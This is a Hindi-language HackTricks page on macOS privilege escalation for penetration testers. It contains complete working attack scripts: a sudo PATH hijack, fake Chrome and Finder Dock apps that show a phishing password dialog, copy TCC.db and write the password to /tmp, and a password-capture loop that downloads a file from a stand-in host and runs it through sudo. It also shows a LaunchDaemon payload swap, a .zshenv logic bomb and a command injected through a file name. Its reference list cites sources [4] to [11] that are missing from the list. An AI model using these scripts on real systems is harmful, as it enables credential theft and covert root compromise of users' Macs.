# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>macOS विशेषाधिकार वृद्धि

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCC विशेषाधिकार वृद्धि

यदि आप TCC विशेषाधिकार वृद्धि के लिए यहाँ आए हैं, तो यहाँ जाएँ:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Linux में विशेषाधिकार वृद्धि

Linux या अन्य Unix-जैसी प्रणालियों को प्रभावित करने वाली विशेषाधिकार-वृद्धि की कई तकनीकें macOS पर भी लागू होती हैं। देखें:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>उपयोगकर्ता की सहभागिता

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo का दुरुपयोग

आप मूल [sudo हाइजैकिंग तकनीक Linux विशेषाधिकार-वृद्धि पोस्ट में](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking) पा सकते हैं।

हालाँकि, macOS उपयोगकर्ता के **`PATH`** को तब **बनाए रखता है** , जब वह **`sudo`** चलाता है। इसका मतलब है कि इस हमले को अंजाम देने का एक और तरीका यह होगा कि **sudo चलाते समय** पीड़ित द्वारा इस्तेमाल की जाने वाली अन्य बाइनरीज़ को **हाइजैक** किया जाए:

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

ध्यान दें कि टर्मिनल का उपयोग करने वाले उपयोगकर्ता के पास संभवतः **Homebrew इंस्टॉल** होगा। इसलिए **`/opt/homebrew/bin`** में बाइनरीज़ को हाइजैक करना संभव है।

### <span class="translation-source-anchor" id="dock-impersonation"></span>Dock का प्रतिरूपण

कुछ **सोशल इंजीनियरिंग** का इस्तेमाल करके, आप डॉक में **उदाहरण के लिए Google Chrome का रूप धारण** कर सकते हैं और असल में अपनी स्क्रिप्ट चला सकते हैं:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
कुछ सुझाव:

- Dock में जाँचें कि Chrome मौजूद है या नहीं; यदि है, तो उस प्रविष्टि को **हटाएँ** और Dock array में **नकली** **Chrome प्रविष्टि को उसी स्थान पर** **जोड़ें**।

<details>
<summary>Chrome Dock प्रतिरूपण स्क्रिप्ट</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
कुछ सुझाव:

- आप **Finder को Dock से नहीं हटा सकते**, इसलिए यदि आप इसे Dock में जोड़ने जा रहे हैं, तो नकली Finder को असली Finder के ठीक बगल में रख सकते हैं। इसके लिए आपको **नकली Finder प्रविष्टि Dock array की शुरुआत में जोड़नी होगी**।
- एक अन्य विकल्प यह है कि इसे Dock में न रखें और बस खोलें; “Finder का Finder को नियंत्रित करने के लिए कहना” इतना अजीब नहीं है।
- एक भयानक डायलॉग बॉक्स के साथ पासवर्ड पूछे बिना **रूट तक विशेषाधिकार बढ़ाने** का एक और विकल्प है Finder से किसी विशेषाधिकार-प्राप्त कार्रवाई को करने के लिए सचमुच पासवर्ड पूछने को कहना:
  - Finder से **`/etc/pam.d`** में एक नई **`sudo`** फ़ाइल कॉपी करने को कहें (पासवर्ड माँगने वाला प्रॉम्प्ट बताएगा कि “Finder, sudo कॉपी करना चाहता है”)
  - Finder से एक नया **Authorization Plugin** कॉपी करने को कहें (आप फ़ाइल का नाम नियंत्रित कर सकते हैं, ताकि पासवर्ड माँगने वाला प्रॉम्प्ट बताए कि “Finder, Finder.bundle कॉपी करना चाहता है”)

<details>
<summary>Finder Dock प्रतिरूपण स्क्रिप्ट</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>पासवर्ड प्रॉम्प्ट फ़िशिंग + sudo का पुनः उपयोग

मैलवेयर अक्सर उपयोगकर्ता की सहभागिता का दुरुपयोग करके **sudo-सक्षम पासवर्ड हासिल करता है** और उसे प्रोग्रामेटिक रूप से दोबारा इस्तेमाल करता है। एक आम प्रक्रिया:

1. `whoami` से लॉग-इन उपयोगकर्ता की पहचान करें।
2. `dscl . -authonly "$user" "$pw"` के सफल होने तक **पासवर्ड के लिए बार-बार संकेत दिखाएँ**।
3. क्रेडेंशियल को कैश करें (उदा., `/tmp/.pass`) और विशेषाधिकार प्राप्त कार्रवाइयों के लिए `sudo -S` का उपयोग करें (stdin के ज़रिए पासवर्ड)।

न्यूनतम श्रृंखला का उदाहरण:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

चुराए गए पासवर्ड का फिर **`xattr -c` से Gatekeeper क्वारंटीन हटाने**, LaunchDaemons या अन्य विशेषाधिकार प्राप्त फ़ाइलों की प्रतिलिपि बनाने और अतिरिक्त चरणों को बिना किसी संवाद के चलाने के लिए पुनः उपयोग किया जा सकता है।<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>PAM के ज़रिए हासिल किए गए पासवर्ड की पुष्टि

नेटिव जैसा दिखने वाला सुरक्षित-टेक्स्ट प्रॉम्प्ट किसी खाते का संभावित पासवर्ड ले सकता है और `dscl`, `security` या `osascript` शुरू करने के बजाय, प्रक्रिया के भीतर ही PAM के ज़रिए उसकी पुष्टि कर सकता है। कॉलर `pam_start` से PAM लेन-देन शुरू करता है, conversation callback के ज़रिए संभावित पासवर्ड देता है, `pam_authenticate` को कॉल करता है और `pam_end` से लेन-देन बंद करता है। जाँच विफल होने पर पासवर्ड फ़ील्ड पर वापस जाया जा सकता है; सफल जाँच अलग सत्यापन प्रक्रिया शुरू किए बिना पासवर्ड की पुष्टि करती है। केवल PAM प्रमाणीकरण से कॉलर को **विशेषाधिकार नहीं मिलते** और न ही विशेषाधिकार प्राप्त कार्रवाइयों की अनुमति मिलती है।<sup>[[9]](#references)[[10]](#references)</sup>

अगर लॉगिन और Keychain पासवर्ड मेल खाते हैं, तो हासिल किया गया पासवर्ड उन कार्रवाइयों के लिए भी इस्तेमाल हो सकता है जिनमें मौजूदा Keychain पासवर्ड की आवश्यकता होती है; [Keychain ACL और partition-list की पाबंदियाँ](../macos-red-teaming/macos-keychain.md) देखें।<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>macOS-विशिष्ट नए तरीके (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>बहिष्कृत `AuthorizationExecuteWithPrivileges` अब भी इस्तेमाल करने योग्य

`AuthorizationExecuteWithPrivileges` को 10.7 में बहिष्कृत कर दिया गया था, लेकिन यह **Sonoma/Sequoia पर अब भी काम करता है**। कई व्यावसायिक अपडेटर किसी अविश्वसनीय पाथ के साथ `/usr/libexec/security_authtrampoline` चलाते हैं। अगर लक्ष्य बाइनरी उपयोगकर्ता द्वारा लिखी जा सकती है, तो आप उसमें ट्रोजन डालकर वैध प्रॉम्प्ट का फायदा उठा सकते हैं:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

विश्वसनीय लगने वाला पासवर्ड डायलॉग दिखाने के लिए इसे **ऊपर बताई गई भेष बदलने की तरकीबों** के साथ मिलाएँ।


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>विशेषाधिकार प्राप्त हेल्पर / XPC की जाँच

कई आधुनिक तृतीय-पक्ष macOS विशेषाधिकार-वृद्धि खामियाँ एक ही तरीके का अनुसरण करती हैं: एक **root LaunchDaemon** , **`/Library/PrivilegedHelperTools`** से **Mach/XPC सेवा** उपलब्ध कराता है, फिर हेल्पर या तो **क्लाइंट की पुष्टि नहीं करता**, उसकी पुष्टि **बहुत देर से** करता है (PID रेस), या **root मेथड** उपलब्ध कराता है जो **उपयोगकर्ता-नियंत्रित पाथ/स्क्रिप्ट** का इस्तेमाल करता है। VPN क्लाइंट, गेम लॉन्चर और अपडेटर में हाल की कई हेल्पर खामियों के पीछे यही बग श्रेणी है।<sup>[[2]](#references)</sup>

त्वरित प्रारंभिक जाँच सूची:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

इन हेल्पर पर विशेष ध्यान दें जो:

- `launchd` में जॉब लोड रहने के कारण, अनइंस्टॉल **होने के बाद भी** अनुरोध स्वीकार करते रहते हैं
- **`/Applications/...`** या गैर-root उपयोगकर्ताओं के लिखने योग्य अन्य पाथ से स्क्रिप्ट चलाते हैं या कॉन्फ़िगरेशन पढ़ते हैं
- **PID-आधारित** या **केवल बंडल-ID** वाले पीयर सत्यापन पर निर्भर करते हैं, जिसमें रेस की संभावना हो सकती है

हेल्पर प्राधिकरण संबंधी बग के बारे में अधिक जानकारी के लिए [यह पृष्ठ](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md) देखें।

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>रूट शेल को दिए गए फ़ाइलसिस्टम पथ

विशेषाधिकार-प्राप्त फ़ाइल-मॉनिटरिंग एजेंट किसी सामान्य फ़ाइल निर्माण को कोड निष्पादन में बदल सकता है, यदि वह इवेंट का `srcFile` या `trgfile` पथ किसी कमांड में फ़ॉर्मैट करके उसे `/bin/bash -c` के रूप में `NSTask` से चलाता है। रिपोर्ट किए गए Proofpoint ITM macOS एजेंट संस्करण 4.4.3.148–5.0.1 में, रूट FAM सेवा ऐसा तब करती थी जब OneDrive Known Folder Move (KFM), प्रबंधित `~/Documents` या `~/Desktop` के अंतर्गत बदलावों की सूचना देता था। पथ के चारों ओर दोहरे उद्धरण चिह्न लगाने से इसकी **रक्षा नहीं** होती: Bash दोहरे उद्धरण चिह्नों के भीतर भी `$(...)` और बैकटिक का मूल्यांकन करता है।<sup>[[11]](#references)</sup>

अधिकृत परीक्षण के लिए, पुष्टि करें कि FAM रूट के रूप में चलता है और OneDrive KFM-प्रबंधित डायरेक्टरी से इवेंट प्राप्त करता है। नियंत्रित फ़ाइलनाम में शेल सिंटैक्स अक्षरशः होना चाहिए, और उसे बनाने वाले शेल में उसका निष्पादन नहीं होना चाहिए। फ़ाइलनाम में `/` नहीं हो सकता, इसलिए पथ शामिल करने वाले सब्स्टिट्यूशन को एकल फ़ाइलनाम के रूप में इस्तेमाल नहीं किया जा सकता। मार्कर फ़ाइल के स्वामित्व से अनुमान लगाने के बजाय सेवा की प्रभावी पहचान सत्यापित करें।<sup>[[11]](#references)</sup>

**काम न करने वाली फ़ाइलनाम जाँच:** नीचे दिया गया उदाहरण इच्छित फ़ाइल नहीं बनाता। लिटरल सब्स्टिट्यूशन में मौजूद `/` को पथ विभाजक माना जाता है, फ़ाइलनाम का हिस्सा नहीं; इसलिए अंतिम रीड से रूट के रूप में निष्पादन की पुष्टि नहीं हो सकती।<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Microsoft Information Protection (MIP) लेबल जाँच के दौरान `.docx`, `.xlsx`, और `.pptx` फ़ाइलों पर भी पथ को शेल में भेजने की यही गलती हुई: `OITMIPLabels.initWithFile:` ने `/usr/bin/file` के लिए शेल कमांड बनाया, जबकि `getXMLFromDoc:` ने `docProps/custom.xml` के लिए `unzip -p` कमांड बनाया। यह उसी इंजेक्शन का **वैकल्पिक ट्रिगर** है, कोई अलग एक्सप्लॉइट प्रिमिटिव नहीं; परीक्षण से पहले पुष्टि करें कि लेबल-प्रोसेसिंग सुविधा वास्तव में नियंत्रित फ़ाइल को संभालती है।<sup>[[11]](#references)</sup>

बाइनरी समीक्षा के लिए, ARM64 Mach-O एजेंट में `NSTask setLaunchPath:` कॉल साइटों की जाँच करें, `/bin/bash` स्ट्रिंग के उपयोगों का पता लगाएँ, और `NSString stringWithFormat:` के आर्ग्युमेंट को फ़ाइलसिस्टम इवेंट या दस्तावेज़ पथों तक ट्रेस करें। फ़ाइल निर्माण, FileProvider डिलीवरी और सेवा द्वारा प्रोसेसिंग के बीच संबंध देखने के लिए `fs_usage` का इस्तेमाल करें। रिपोर्ट किए गए तरीकों में शेल लॉन्च का पैटर्न समान था; ट्रेसिंग की बुनियादी जानकारी के लिए [macOS ऐप निरीक्षण](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) देखें।<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>PackageKit स्क्रिप्ट परिवेश इनहेरिटेंस (CVE-2024-27822)

जब तक Apple ने इसे **Sonoma 14.5**, **Ventura 13.6.7** और **Monterey 12.7.5** में ठीक नहीं किया था, उपयोगकर्ता द्वारा शुरू किए गए **`Installer.app`** / **`PackageKit.framework`** के ज़रिए इंस्टॉलेशन, **वर्तमान उपयोगकर्ता के परिवेश में PKG स्क्रिप्ट को root के रूप में चला सकते थे**। इसका अर्थ है कि **`#!/bin/zsh`** का उपयोग करने वाला पैकेज हमलावर की **`~/.zshenv`** लोड करके उसे तब **root** के रूप में चला सकता था, जब पीड़ित पैकेज इंस्टॉल करता था।<sup>[[3]](#references)</sup>

यह **लॉजिक बम** के रूप में खास तौर पर दिलचस्प है: आपको बस उपयोगकर्ता के खाते तक पहुँच और लिखने योग्य शेल स्टार्टअप फ़ाइल चाहिए, फिर आप उपयोगकर्ता द्वारा किसी भी कमज़ोर **zsh-आधारित** इंस्टॉलर को चलाने की प्रतीक्षा करते हैं। यह आम तौर पर **MDM/Munki** परिनियोजनों पर लागू **नहीं** होता, क्योंकि वे root उपयोगकर्ता के परिवेश में चलते हैं।<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

इंस्टॉलर-विशिष्ट दुरुपयोग की गहराई से जानकारी के लिए [यह पृष्ठ](macos-files-folders-and-binaries/macos-installers-abuse.md) भी देखें।

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>`.localized` के ज़रिए इंस्टॉलर गंतव्य टकराव

कुछ तृतीय-पक्ष इंस्टॉलर एक root LaunchDaemon पंजीकृत करते हैं, जिसका एक्ज़ीक्यूटेबल `/Applications/Target.app` के भीतर एक निश्चित पथ से संदर्भित होता है। यदि कोई हमलावर पहले **अलग बंडल पहचानकर्ता** के साथ यह बंडल बना सकता है, तो Installer उस नकली बंडल को बनाए रख सकता है और वास्तविक ऐप को `/Applications/Target.localized/Target.app` में रख सकता है। डेमन अब भी मूल पथ की ओर संकेत करता है। इसलिए, नकली बंडल के भीतर हमलावर-नियंत्रित एक्ज़ीक्यूटेबल बाद में root के रूप में चल सकता है।<sup>[[8]](#references)</sup>

महत्वपूर्ण पूर्वशर्तें हैं:<sup>[[8]](#references)</sup>

1. हमलावर अपेक्षित एप्लिकेशन पथ बना या नियंत्रित कर सकता है।
2. पैकेज विरोधी बंडल को हटाता नहीं है।
3. विशेषाधिकार-प्राप्त जॉब उस बंडल के भीतर हार्ड-कोड किए गए पथ का उपयोग करता है।
4. उपयोगकर्ता या MDM वर्कफ़्लो पैकेज इंस्टॉल करके जॉब पंजीकृत करता है।

स्थानांतरित बंडलों को खोजें, फिर अगले अनुभाग में दिए गए गणना लूप से LaunchDaemon के लक्ष्यों की जाँच करें:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

अधिक सुरक्षित इंस्टॉलर अंतिम बंडल स्थान निर्धारित करता है और विशेषाधिकार-प्राप्त एक्ज़ीक्यूटेबल को `/Library/PrivilegedHelperTools` जैसे root-स्वामित्व वाले स्थान पर रखता है। जॉब पंजीकृत या शुरू करने से पहले उसे स्वामित्व और कोड हस्ताक्षर की भी पुष्टि करनी चाहिए।<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>लिखने योग्य LaunchDaemon लक्ष्य पर कब्ज़ा

LaunchDaemon plist का स्वामी root हो सकता है, जबकि उसकी `Program` या पहली `ProgramArguments` प्रविष्टि किसी उपयोगकर्ता द्वारा लिखे जा सकने वाले डायरेक्टरी की ओर संकेत करती है। केवल एक्ज़ीक्यूटेबल मोड नहीं, बल्कि **पूरा पथ** जाँचें। यदि पैरेंट डायरेक्टरी लिखने योग्य है, तो हमलावर root-स्वामित्व वाले एक्ज़ीक्यूटेबल का नाम बदलकर उसी पथ पर उसका प्रतिस्थापन बना सकता है। जॉब अगली बार शुरू होने पर प्रतिस्थापन root के रूप में चलता है। रीबूट या सामान्य सेवा रीस्टार्ट पर्याप्त है। हमलावर को सिस्टम डोमेन में `launchctl bootstrap` चलाने की अनुमति की आवश्यकता नहीं होती।<sup>[[7]](#references)</sup>

पहले हर लक्ष्य और उसके निकटतम पैरेंट की सूची बनाएँ:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

जब फ़ाइल या उसका पैरेंट लिखने योग्य हो, तो मूल बाइनरी को सुरक्षित रखें और उस पथ पर एक निष्पादन योग्य पेलोड रखें। फिर पहले से लोड किए गए डेमॉन के पुनः शुरू होने की प्रतीक्षा करें।<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>XNU SMR क्रेडेंशियल-पॉइंटर रेस (CVE-2025-24118)

कमज़ोर `kauth_cred_proc_update` पथ ने `proc_ro.p_ucred` को गैर-एटॉमिक `zalloc_ro_mut` API से अपडेट किया, जबकि SMR रीडर बिना लॉक के पॉइंटर लोड कर रहे थे। सार्वजनिक ट्रिगर में विशेष रूप से तैयार की गई setgid बाइनरी का उपयोग होता है। एक थ्रेड अपनी वास्तविक और प्रभावी ग्रुप ID के बीच स्विच करता है, जबकि दूसरा थ्रेड बार-बार `getgid()` जैसी सिस्टम कॉल करता है।<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

इसे तैयार रूट एक्सप्लॉइट नहीं, बल्कि **रेस प्रिमिटिव** मानें। प्रकाशित PoC एक फटा हुआ क्रेडेंशियल पॉइंटर दिखाता है। इसका आम तौर पर अंत कर्नेल पैनिक में होता है। शोधकर्ता ने करप्शन को केवल Intel पर पुनरुत्पादित किया और परिणामी क्रेडेंशियल ऑब्जेक्ट पर नियतात्मक नियंत्रण का तरीका नहीं दिया। Apple ने macOS 15.3 में अपडेट को एटॉमिक पॉइंटर एक्सचेंज में बदल दिया।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Migration Assistant के ज़रिए SIP बायपास (“Migraine”, CVE-2023-32369)

यदि आपके पास पहले से रूट एक्सेस है, तब भी SIP सिस्टम स्थानों पर लिखने से रोकता है। **Migraine** बग, Migration Assistant एंटाइटलमेंट `com.apple.rootless.install.heritable` का दुरुपयोग करके ऐसी चाइल्ड प्रोसेस शुरू करता है जिसे SIP बायपास विरासत में मिलता है और जो सुरक्षित पथों (जैसे, `/System/Library/LaunchDaemons`) को ओवरराइट करती है।<sup>[[5]](#references)</sup> यह चेन:

1. चल रहे सिस्टम पर रूट एक्सेस प्राप्त करें।
2. हमलावर-नियंत्रित बाइनरी चलाने के लिए तैयार की गई स्थिति के साथ `systemmigrationd` को ट्रिगर करें।
3. विरासत में मिले एंटाइटलमेंट का उपयोग करके SIP-सुरक्षित फ़ाइलों में पैच करें, जो रीबूट के बाद भी बना रहता है।

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>NSPredicate/XPC एक्सप्रेशन स्मगलिंग (CVE-2023-23530/23531 बग श्रेणी)

Apple के कई डेमॉन XPC के ज़रिए **NSPredicate** ऑब्जेक्ट स्वीकार करते हैं और केवल `expressionType` फ़ील्ड की जाँच करते हैं, जिसे हमलावर नियंत्रित कर सकता है। मनमाने सेलेक्टर का मूल्यांकन करने वाला प्रेडिकेट तैयार करके, आप **रूट/सिस्टम XPC सेवाओं में कोड निष्पादन** हासिल कर सकते हैं (जैसे, `coreduetd`, `contextstored`)। जब इसे शुरुआती ऐप सैंडबॉक्स एस्केप के साथ जोड़ा जाता है, तो यह **उपयोगकर्ता से पुष्टि माँगे बिना विशेषाधिकार बढ़ाने** की सुविधा देता है। ऐसे XPC एंडपॉइंट खोजें जो प्रेडिकेट को डिसेरियलाइज़ करते हैं और जिनमें मज़बूत विज़िटर नहीं है।<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - रूट विशेषाधिकार वृद्धि

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC बायपास और विशेषाधिकार वृद्धि

**कोई भी उपयोगकर्ता** (यहाँ तक कि बिना विशेषाधिकार वाले उपयोगकर्ता भी) `-o noowners` के साथ Time Machine स्नैपशॉट बना और माउंट कर सकता है तथा उस स्नैपशॉट की **सभी फ़ाइलों तक पहुँच** प्राप्त कर सकता है, जिससे लाइव वॉल्यूम पर स्वामित्व जाँच को दरकिनार किया जा सकता है। केवल इतना विशेषाधिकार आवश्यक है कि उपयोग किए जा रहे ऐप्लिकेशन (जैसे `Terminal`) को **पूर्ण डिस्क पहुँच** (`kTCCServiceSystemPolicyAllfiles`) प्राप्त हो।

कमांड और पूरा स्पष्टीकरण TCC बायपास पेज पर हैं:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>संवेदनशील जानकारी

इसका उपयोग विशेषाधिकार बढ़ाने के लिए किया जा सकता है:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Pentest Partners - 2025, इन्फ़ोस्टीलर का वर्ष](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: macOS के लिए AWS Client VPN में स्थानीय विशेषाधिकार वृद्धि](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: macOS PackageKit में विशेषाधिकार वृद्धि](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
